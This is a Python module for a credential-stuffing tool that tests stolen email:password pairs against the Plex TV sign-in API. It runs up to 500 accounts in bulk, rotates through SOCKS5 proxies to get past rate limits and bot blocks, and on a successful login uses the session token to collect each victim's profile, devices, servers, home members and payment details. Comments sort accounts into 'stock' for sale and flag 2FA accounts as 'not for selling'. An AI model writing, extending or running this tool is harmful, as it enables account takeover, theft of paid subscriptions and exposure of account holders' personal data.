"""Plex TV mail:pass checker — requests-only.

Mohamad 2026-12-16: "plex tv not plex pass" — service renamed
Plex TV; capture is the FULL account (username/email/country/
roles/home/devices/servers/profile/settings), Plex Pass is
only one part of it. Internal key stays plexpass (stock/DB).

Route dummy-proven 2026-12-15:
  POST https://plex.tv/api/v2/users/signin {login, password}
    X-Plex-Client-Identifier/Product headers; dummy ->
    401 code 1001 "User could not be authenticated" =
    real wrong-password, no captcha (direct + owned egress).
  Success returns user object with authToken; capture via
  /api/v2/user, /user/subscriptions, /devices, /resources,
  /home/users (parsers shared with plex.py cookie module).
Premium ONLY explicit Plex Pass (role/subscription active);
on-hold/grace separate; 2FA/problem excluded from stock.
Token used in memory only, never in capture.
"""
from __future__ import annotations
import os, threading, time, uuid
import streamcheck as sc
import plex as plexmod

SERVICE = "Plex TV"; EMOJI = "🎬"; CMD = "plextv"
TV_CMD = "plextv"
BULK_CAP = 500; BULK_CONCURRENCY = 6; GATE_START = 3
BULK_DELAY_S = 0.2
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
API = "https://plex.tv"
parse_plexpass_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength

def parse_plexpass_cookies(data, filename=""):
    return sc.parse_cookies(data, filename, session_names=())
def extract_plexpass_code(text): return None

_PROXIES = [p.strip() for p in os.environ.get(
    "PLEXPASS_PROXIES",
    ",socks5h://127.0.0.1:18081,socks5h://127.0.0.1:18085,"
    "socks5h://127.0.0.1:18084,socks5h://127.0.0.1:18082,"
    "socks5h://127.0.0.1:18083").split(",")]
# first entry "" = direct
_bad_until = {}; _lock = threading.Lock(); _rr = [0]
def _proxy_order():
    now = time.time()
    with _lock:
        _rr[0] += 1
        start = _rr[0] % max(1, len(_PROXIES)); bad = dict(_bad_until)
    ordered = _PROXIES[start:] + _PROXIES[:start]
    good = [p for p in ordered if bad.get(p, 0) <= now]
    return good or ordered
def _mark_bad(proxy):
    with _lock:
        _bad_until[proxy] = time.time() + 180

def _headers(token=None):
    h = {"User-Agent": plexmod.USER_AGENT,
         "Accept": "application/json",
         "X-Plex-Client-Identifier": str(uuid.uuid4()),
         "X-Plex-Product": "Plex Web",
         "X-Plex-Version": "4.0.0",
         "X-Plex-Platform": "Chrome",
         "X-Plex-Device": "Windows"}
    if token:
        h["X-Plex-Token"] = token
    return h

def _session(proxy=None):
    return sc.make_session(API, API + "/", proxy=proxy or None)

def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}

def build_capture(email, account, live_check=None):
    a = account or {}
    plex_pass = a.get("plex_pass")
    on_hold = True if (a.get("on_hold") or a.get("grace_period")) else None
    expiry = a.get("ends_at") or a.get("renews_at")
    days = sc.days_left(expiry) if expiry else None
    plan_raw = str(a.get("plan") or "")
    plan = {"lifetime": "Lifetime", "monthly": "Monthly",
            "yearly": "Yearly"}.get(plan_raw.lower(), plan_raw) or None
    if plan == "Lifetime":
        expiry = None; days = None
    expired = None
    if not plex_pass and (a.get("subscription_id") or plan) \
            and days is not None and days < 0:
        expired = True
    if plex_pass and not on_hold:
        is_premium = True
    elif plex_pass is False or expired:
        is_premium = False
    else:
        is_premium = None
    twofa = True if a.get("two_factor") else None
    problem = True if (a.get("restricted") and a.get("guest")) else None
    devices = a.get("devices") or []
    servers = a.get("servers") or []
    home_users = a.get("home_users") or []
    price = a.get("next_billing_price")
    cap = {
        "membership": ("Premium" if is_premium else
                       "Free" if is_premium is False else
                       "Plan unknown"),
        "plan": plan or ("Plex Pass" if plex_pass else None),
        "plex_pass": plex_pass,
        "subscription_status": a.get("subscription_status"),
        "subscription_state": a.get("subscription_state"),
        "active": True if is_premium else (
            False if is_premium is False else None),
        "is_premium": is_premium,
        "plan_active": True if is_premium else (
            False if is_premium is False else None),
        "plan_unknown": True if is_premium is None else None,
        "expiry": expiry,
        "days_left": days,
        "auto_renew": (False if a.get("subscription_canceled")
                       else True if a.get("renews_at") else None),
        "cancelled": a.get("subscription_canceled"),
        "on_hold": on_hold,
        "expired": expired,
        "twofa": twofa,
        "problem": problem,
        "subscribed_at": sc.fmt_date(a.get("subscribed_at")),
        "starts_at": a.get("starts_at"),
        "price": price,
        "currency": a.get("subscription_currency"),
        "tax_amount": a.get("tax_amount"),
        "payment_method": a.get("payment_service"),
        "subscription_country": a.get("subscription_country"),
        "can_cancel": a.get("can_cancel"),
        "can_upgrade": a.get("can_upgrade"),
        "features_count": a.get("subscription_feature_count"),
        "past_subscriptions": a.get("past_subscriptions_count"),
        "username": a.get("username"),
        "email_masked": sc.mask_email(a.get("email") or email),
        "name": a.get("friendly_name") or a.get("title"),
        "email_verified": a.get("confirmed"),
        "country": (sc.country_label(a.get("country"))
                    if a.get("country") else None),
        "locale": a.get("locale"),
        "member_since": a.get("joined_at"),
        "roles": ", ".join(a.get("roles") or []) or None,
        "entitlements": ", ".join(
            (a.get("entitlements") or [])[:12]) or None,
        "services": ", ".join(a.get("services") or []) or None,
        "home_admin": a.get("home_admin"),
        "home_size": a.get("home_size"),
        "max_home_size": a.get("max_home_size"),
        "home_users_count": len(home_users) or None,
        "devices_count": len(devices) or None,
        "devices": "; ".join(
            "%s (%s/%s%s%s)" % (
                d.get("name"), d.get("product"), d.get("platform"),
                ", " + str(d.get("provides"))
                if d.get("provides") else "",
                ", last seen " + str(d.get("last_seen"))
                if d.get("last_seen") else "")
            for d in devices) or None,
        "servers_count": len(servers) or None,
        "servers": "; ".join(
            "%s%s%s" % (x.get("name"),
                        " (owned)" if x.get("owned") else "",
                        ", last seen " + str(x.get("last_seen"))
                        if x.get("last_seen") else "")
            for x in servers) or None,
        "account_id": a.get("user_id"),
        "uuid": a.get("uuid"),
        "subscription_id": a.get("subscription_id"),
        # --- full account, not only Plex Pass (2026-12-16) ---
        "subscription_description": a.get("subscription_description"),
        "subscription_type": a.get("subscription_type"),
        "plan_mode": a.get("plan_mode"),
        "subscription_features": ", ".join(
            str(x) for x in (a.get("subscription_features") or [])
            ) or None,
        "can_reactivate": a.get("can_reactivate"),
        "can_upsell": a.get("can_upsell"),
        "can_downgrade": a.get("can_downgrade"),
        "can_convert": a.get("can_convert"),
        "can_retry_charge": a.get("can_retry_charge"),
        "backup_codes": a.get("backup_codes"),
        "has_password": a.get("has_password"),
        "email_only_auth": a.get("email_only_auth"),
        "protected": a.get("protected"),
        "restricted": a.get("restricted"),
        "guest": a.get("guest"),
        "anonymous": a.get("anonymous"),
        "experimental_features": a.get("experimental_features"),
        "ads_consent": a.get("ads_consent"),
        "mailing_list": a.get("mailing_list_status"),
        "attribution_partner": a.get("attribution_partner"),
        "scrobble_types": a.get("scrobble_types"),
        "remember_expires_at": a.get("remember_expires_at"),
        "home_name": (a.get("home") or {}).get("home_name")
            if isinstance(a.get("home"), dict) else None,
        "home_id": (a.get("home") or {}).get("home_id")
            if isinstance(a.get("home"), dict) else None,
        "guest_enabled": (a.get("home") or {}).get("guest_enabled")
            if isinstance(a.get("home"), dict) else None,
        "max_home_size": a.get("max_home_size"),
        "home_users": ", ".join(
            "%s%s" % (u.get("title") or u.get("username") or "?",
                      " (admin)" if u.get("admin") else
                      " (guest)" if u.get("guest") else
                      " (restricted)" if u.get("restricted") else "")
            for u in home_users) or None,
        "owned_servers_count": sum(
            1 for x in servers if x.get("owned")) or None,
        "playback_profile": "; ".join(
            "%s: %s" % (k.replace("_", " "), v)
            for k, v in (a.get("profile") or {}).items()
            if v not in (None, "")) or None,
        "settings": ", ".join(
            str(x.get("id")) for x in (a.get("settings") or [])
            if isinstance(x, dict) and x.get("id")) or None,
        "login_route": "api/v2/users/signin + user/subscriptions",
        "live_check": live_check,
        "checked_at": sc.checked_at(),
    }
    return {k: v for k, v in cap.items()
            if v not in (None, "", [], {})}

def _check_once(email, password, session=None):
    s = session or _session(_proxy_order()[0])
    try:
        resp = sc.request(
            s, "post", API + "/api/v2/users/signin",
            json={"login": email, "password": password},
            headers=_headers(), timeout=20)
    except Exception as exc:
        name = type(exc).__name__.lower()
        return _fail("network_timeout" if "timeout" in name
                     else "network_error",
                     "Plex login network error (%s)."
                     % type(exc).__name__, email)
    status = resp.status_code
    text = resp.text or ""
    text_l = text.lower()
    if status == 429:
        return _fail("rate_limited", "Plex rate-limited (429).", email)
    if status in (401, 403, 422):
        if any(w in text_l for w in ("verification code",
                                     "two-factor", "two factor",
                                     "2fa", "totp")):
            cap = build_capture(email, {}, live_check="2FA gate")
            cap["twofa"] = True
            return {"alive": True, "verdict": "twofa",
                    "detail": "Plex 2FA code required — not for selling.",
                    "email": email, "capture": cap, "token": None}
        if any(w in text_l for w in ("banned", "suspended",
                                     "disabled", "locked",
                                     "deactivated")):
            cap = build_capture(email, {}, live_check="problem")
            cap["problem"] = True
            return {"alive": True, "verdict": "problem",
                    "detail": "Plex account problem.",
                    "email": email, "capture": cap, "token": None}
        cls = sc.classify_error(SERVICE, status, text)
        if cls and cls[0] in ("bot_blocked", "captcha",
                              "rate_limited"):
            return _fail(cls[0], cls[1], email)
        return _fail("wrong_password",
                     "Plex email/password doesn't match.", email)
    if status not in (200, 201):
        cls = sc.classify_error(SERVICE, status, text)
        if cls:
            return _fail(cls[0], cls[1], email)
        return _fail("login_rejected",
                     "Plex login HTTP %s." % status, email)
    body = sc.resp_json(resp) or {}
    user = body.get("user") if isinstance(body.get("user"), dict) else body
    token = (user.get("authToken") or body.get("authToken")
             or user.get("authentication_token"))
    account = {}
    notes = ["signin ok"]
    if isinstance(user, dict) and user:
        account.update(plexmod._parse_user(user))
        if isinstance(user.get("pastSubscriptions"), list):
            account["past_subscriptions_count"] = len(user["pastSubscriptions"])
    if token:
        for url, parser, key in (
                (plexmod.USER_URL, plexmod._parse_user, None),
                (plexmod.SUBSCRIPTIONS_URL,
                 plexmod._parse_subscriptions, None),
                (plexmod.DEVICES_URL, plexmod._parse_devices,
                 "devices"),
                (plexmod.RESOURCES_URL, plexmod._parse_resources,
                 "servers"),
                (plexmod.HOME_USERS_URL,
                 plexmod._parse_home_users, None),
                (plexmod.SETTINGS_URL, plexmod._parse_settings,
                 "settings")):
            try:
                r = sc.request(s, "get", url,
                               headers=_headers(token), timeout=15)
            except Exception:
                break
            if r.status_code != 200:
                continue
            try:
                raw = r.json()
            except Exception:
                raw = sc.resp_json(r)
            parsed = parser(raw)
            if key:
                account[key] = parsed
            elif isinstance(parsed, dict):
                for f, v in parsed.items():
                    if v not in (None, "", []):
                        account[f] = v
            notes.append(url.rsplit("/", 1)[-1] + " ok")
    cap = build_capture(email, account,
                        live_check="; ".join(notes))
    if cap.get("twofa") is True:
        return {"alive": True, "verdict": "twofa",
                "detail": "Plex 2FA enabled — not for selling.",
                "email": email, "capture": cap, "token": None}
    if cap.get("problem") is True:
        return {"alive": True, "verdict": "problem",
                "detail": "Plex account problem.",
                "email": email, "capture": cap, "token": None}
    return {"alive": True, "verdict": "alive",
            "detail": "Plex login ok.", "email": email,
            "capture": cap, "token": None}

_ROTATE = ("rate_limited", "captcha", "bot_blocked",
           "network_error", "network_timeout", "geo_blocked")

def check_plexpass_account(email, password, session=None):
    if session is not None:
        return _check_once(email, password, session=session)
    last = None
    for proxy in _proxy_order()[:3]:
        last = _check_once(email, password,
                           session=_session(proxy))
        if last.get("verdict") not in _ROTATE:
            return last
        _mark_bad(proxy)
    return last

def check_plexpass_cookies(cookies, source_name=""):
    return _fail("unsupported",
                 "Use /plex for cookies; /plextv is mail:pass.")

def try_plexpass_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported",
            "detail": "Use /plex for TV link codes."}

CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Plex Pass", "plex_pass"),
    ("Username", "username"), ("Email", "email_masked"),
    ("Name", "name"), ("Country", "country"),
    ("Locale", "locale"), ("Member since", "member_since"),
    ("Email verified", "email_verified"),
    ("Roles", "roles"), ("Entitlements", "entitlements"),
    ("Services", "services"),
    ("Status", "subscription_status"),
    ("State", "subscription_state"), ("Active", "active"),
    ("Premium", "is_premium"), ("Expiry", "expiry"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("Cancelled", "cancelled"), ("On Hold", "on_hold"),
    ("Expired", "expired"), ("2FA", "twofa"),
    ("Backup codes", "backup_codes"),
    ("Has password", "has_password"),
    ("Email-only auth", "email_only_auth"),
    ("Protected", "protected"), ("Restricted", "restricted"),
    ("Guest", "guest"), ("Anonymous", "anonymous"),
    ("Problem", "problem"), ("Subscribed", "subscribed_at"),
    ("Starts", "starts_at"), ("Price", "price"),
    ("Currency", "currency"), ("Tax", "tax_amount"),
    ("Payment", "payment_method"),
    ("Sub country", "subscription_country"),
    ("Sub description", "subscription_description"),
    ("Sub type", "subscription_type"),
    ("Plan mode", "plan_mode"),
    ("Features", "features_count"),
    ("Feature list", "subscription_features"),
    ("Past subscriptions", "past_subscriptions"),
    ("Can cancel", "can_cancel"),
    ("Can upgrade", "can_upgrade"),
    ("Can reactivate", "can_reactivate"),
    ("Experimental", "experimental_features"),
    ("Ads consent", "ads_consent"),
    ("Mailing list", "mailing_list"),
    ("Home", "home_name"), ("Home admin", "home_admin"),
    ("Home size", "home_size"),
    ("Max home size", "max_home_size"),
    ("Home users", "home_users_count"),
    ("Home members", "home_users"),
    ("Guest enabled", "guest_enabled"),
    ("Devices count", "devices_count"), ("Devices", "devices"),
    ("Servers count", "servers_count"),
    ("Owned servers", "owned_servers_count"),
    ("Servers", "servers"),
    ("Playback profile", "playback_profile"),
    ("Settings", "settings"),
    ("Account ID", "account_id"), ("UUID", "uuid"),
    ("Home ID", "home_id"),
    ("Subscription ID", "subscription_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "days_left", "auto_renew", "cancelled",
            "on_hold", "price", "currency", "tax_amount",
            "payment_method", "subscription_country"}
_GROUPS = [
    ("Account", "user", "👤",
     ("membership", "username", "email_masked", "name",
      "country", "locale", "member_since", "email_verified",
      "roles", "entitlements", "services", "twofa",
      "backup_codes", "has_password", "email_only_auth",
      "protected", "restricted", "guest", "anonymous",
      "problem", "experimental_features", "ads_consent",
      "mailing_list", "account_id", "uuid")),
    ("Plan", "crown", "👑",
     ("plan", "plex_pass", "subscription_status",
      "subscription_state", "active", "is_premium", "expiry",
      "days_left", "auto_renew", "cancelled", "on_hold",
      "expired", "subscribed_at", "starts_at", "price",
      "currency", "tax_amount", "features_count",
      "subscription_features", "subscription_description",
      "subscription_type", "plan_mode", "past_subscriptions",
      "can_cancel", "can_upgrade", "can_reactivate",
      "subscription_id")),
    ("Payment", "card", "💳",
     ("payment_method", "subscription_country")),
    ("Home & Devices", "home", "🏠",
     ("home_name", "home_admin", "home_size", "max_home_size",
      "home_users_count", "home_users", "guest_enabled",
      "devices_count", "devices", "servers_count",
      "owned_servers_count", "servers", "playback_profile",
      "settings", "home_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]

def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)

def format_plexpass_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)

def format_plexpass_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)

def format_plexpass_progress(done, total, hits=0, premium=0, free=0,
                             failed=0, stage="checking", skipped=0,
                             elapsed_s=None, last_hits=None,
                             bad=None, errors=None, on_hold=0,
                             expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)

def format_plexpass_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)

def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)

def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)

def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
